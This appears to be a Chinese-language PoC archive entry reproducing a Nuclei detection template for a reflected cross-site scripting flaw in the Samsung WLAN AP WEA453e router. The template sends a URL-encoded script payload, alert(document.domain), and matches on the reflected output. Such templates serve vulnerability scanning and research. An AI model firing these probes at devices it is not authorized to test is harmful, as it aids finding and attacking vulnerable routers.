---
title: 'samsung-wlan-ap-xss: Samsung WLAN AP WEA453e - Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: ''
product: samsung-wlan-ap-xss
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/samsung/samsung-wlan-ap-xss.yaml
biupoc_url: https://poc.biu.life/ti/15E0c3p0AM0tzB02nZPO-qVx8sa5xvNcW0OBnHKRwMskDVsYVYJgGDs88A20zMt5GhyG_KC1rydpO7IhOeM1opXvqDoiDKSCeADjO3_F5Z3NAw3N4ru0
references:
- https://omriinbar.medium.com/samsung-wlan-ap-wea453e-vulnerabilities-7aa4a57d4dba
- https://gbhackers.com/samsung-wlan-ap-flaws/
- https://www.vulncheck.com/advisories/samsung-wlan-ap-wea453e-unauthenticated-rce
- https://beaglesecurity.com/blog/vulnerability/samsung-wlan-ap-wea453e-rce.html
- https://cve.imfht.com/detail/CVE-2025-34068?lang=en
- https://github.com/advisories/GHSA-93wv-9xc2-q2rq
- https://s4e.io/tools/samsung-wlan-ap-remote-code-execution
- https://db.gcve.eu/search?vendor=Samsung+Electronics&product=WLAN+AP+WEA453e
---

# samsung-wlan-ap-xss: Samsung WLAN AP WEA453e - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/15E0c3p0AM0tzB02nZPO-qVx8sa5xvNcW0OBnHKRwMskDVsYVYJgGDs88A20zMt5GhyG_KC1rydpO7IhOeM1opXvqDoiDKSCeADjO3_F5Z3NAw3N4ru0) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：samsung-wlan-ap-xss
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Samsung WLAN AP WEA453e router contains a cross-site scripting vulnerability. An attacker can execute arbitrary script and thus steal cookie-based authentication credentials and launch other attacks.

## PoC

```yaml
id: samsung-wlan-ap-xss

info:
  name: Samsung WLAN AP WEA453e - Cross-Site Scripting
  author: pikpikcu
  severity: high
  description: Samsung WLAN AP WEA453e router contains a cross-site scripting vulnerability. An attacker can execute arbitrary script and thus steal cookie-based authentication credentials and launch other attacks.
  reference:
    - https://iryl.info/2020/11/27/exploiting-samsung-router-wlan-ap-wea453e/
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N
    cvss-score: 7.2
    cwe-id: CWE-80
  metadata:
    max-request: 1
  tags: xss,samsung,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/%3Cscript%3Ealert(document.domain)%3C/script%3E"

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "/tmp/www/<script>alert(document.domain)</script>"
        part: body

      - type: status
        status:
          - 404

      - type: word
        words:
          - "text/html"
        part: header
# digest: 4b0a00483046022100f6eb8639395a7c12aa54c7a1aba6ca5611a926c19de23e09543518583b29452c022100d6fc0e7c561c883f763ad23f178194dfc3142877318fefc539d895b1490bddbf:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_samsung-wlan-ap-xss-samsung-wlan-ap-wea453e-cross-site-scripting.yaml`](../../pocs/2025/2025_samsung-wlan-ap-xss-samsung-wlan-ap-wea453e-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/samsung/samsung-wlan-ap-xss.yaml
- https://omriinbar.medium.com/samsung-wlan-ap-wea453e-vulnerabilities-7aa4a57d4dba
- https://gbhackers.com/samsung-wlan-ap-flaws/
- https://www.vulncheck.com/advisories/samsung-wlan-ap-wea453e-unauthenticated-rce
- https://beaglesecurity.com/blog/vulnerability/samsung-wlan-ap-wea453e-rce.html
- https://cve.imfht.com/detail/CVE-2025-34068?lang=en
- https://github.com/advisories/GHSA-93wv-9xc2-q2rq
- https://s4e.io/tools/samsung-wlan-ap-remote-code-execution
- https://db.gcve.eu/search?vendor=Samsung+Electronics&product=WLAN+AP+WEA453e
